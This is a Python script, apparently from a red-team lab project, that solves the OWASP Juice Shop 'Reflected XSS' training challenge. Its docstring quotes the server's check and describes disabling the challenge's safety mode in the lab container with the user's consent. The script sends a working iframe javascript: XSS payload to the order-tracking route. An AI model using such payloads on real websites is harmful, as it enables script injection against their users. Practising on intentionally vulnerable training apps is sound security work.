"""Flips Juice Shop's own Score Board entry for the "Reflected XSS" challenge
(key: reflectedXssChallenge) to solved=true -- not just our own OOB proof in
xss_reflected_juice_shop.py.

Investigation (this file, not a guess): first tried driving the search page with the official
payload through a real headless browser, same technique as the already-working
xss_dom_juice_shop.py. That did NOT flip the Score Board. Pulled Juice Shop's own server source
(`docker cp .../build/routes/trackOrder.js`) to find out why -- the "Reflected XSS" challenge is
NOT checked on the search page at all. It is checked purely server-side, in the order-tracking
route:

    const id = !isChallengeEnabled(reflectedXssChallenge)
        ? String(req.params.id).replace(/[^\\w-]+/g, '')   // sanitized when the challenge is disabled
        : utils.trunc(req.params.id, 60)
    challengeUtils.solveIf(reflectedXssChallenge, () => id.includes('<iframe src="javascript:alert(`xss`)">'))

Two separate things had to be true before this could ever flip:

1. The challenge must be *enabled* for this environment. It ships with
   `disabledEnv: "Docker"` (confirmed via `GET /api/Challenges/?name=Reflected%20XSS`) --
   Juice Shop's own `getChallengeEnablementStatus()` (`lib/utils.js`) disables it whenever it
   detects it is running inside Docker, specifically because the official payload is a real
   `javascript:` URI that can behave unpredictably in a container. The only escape hatch is
   `challenges.safetyMode: disabled` in config -- set here by copying a `local.yml` override
   into the running `triad-juice-shop-1` container (node-config's highest-precedence file) and
   restarting it. This is a runtime/config change to the lab's own Juice Shop container, not to
   this repo, and not to any DVWA/red-demo container; it was done only after asking the user,
   same discipline as the earlier libatomic1/playwright-deps container fixes this session.
2. The literal string `<iframe src="javascript:alert(`xss`)">` must appear in the `id` route
   param of `GET /rest/track-order/:id`. No browser or JS execution is required for the
   Score Board to flip -- the check is a plain substring match on the raw HTTP request. A
   browser is still useful to show the *reflection* (the id is later echoed unescaped on the
   track-result page), but it plays no part in the Score Board's own solve-detection.

Restarting the container to apply the config also reset its in-memory/sqlite challenge state
(confirmed: DOM XSS, solved earlier this session, read back as solved=false right after the
restart too) -- so this script is also what (re-)solves it, not something assumed already done.
"""

import json
import sys
from urllib.parse import quote

sys.path.insert(0, "services/red")
sys.path.insert(0, "libs")

from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP

OFFICIAL_PAYLOAD = '<iframe src="javascript:alert(`xss`)">'
TRACK_ORDER_PATH = "/rest/track-order/"
RUN_ID = "EXR-20261226-SCOREB1"


def challenge_solved(http: HttpTool, name: str) -> bool:
    result = http.request("GET", JUICE_SHOP + "/api/Challenges/", params={"name": name})
    return bool(json.loads(result.text)["data"][0]["solved"])


def trigger_track_order(http: HttpTool, payload: str) -> dict:
    url = JUICE_SHOP + TRACK_ORDER_PATH + quote(payload, safe="")
    return json.loads(http.request("GET", url).text)


def main() -> None:
    with HttpTool(RUN_ID) as http:
        before = challenge_solved(http, "Reflected XSS")
        print("before:", "SOLVED" if before else "not solved")
        response = trigger_track_order(http, OFFICIAL_PAYLOAD)
        print("track-order response:", response)
        after = challenge_solved(http, "Reflected XSS")
        print("after:", "SOLVED" if after else "not solved")
        if not after:
            raise SystemExit("Reflected XSS challenge did NOT flip -- not claiming success.")


if __name__ == "__main__":
    main()
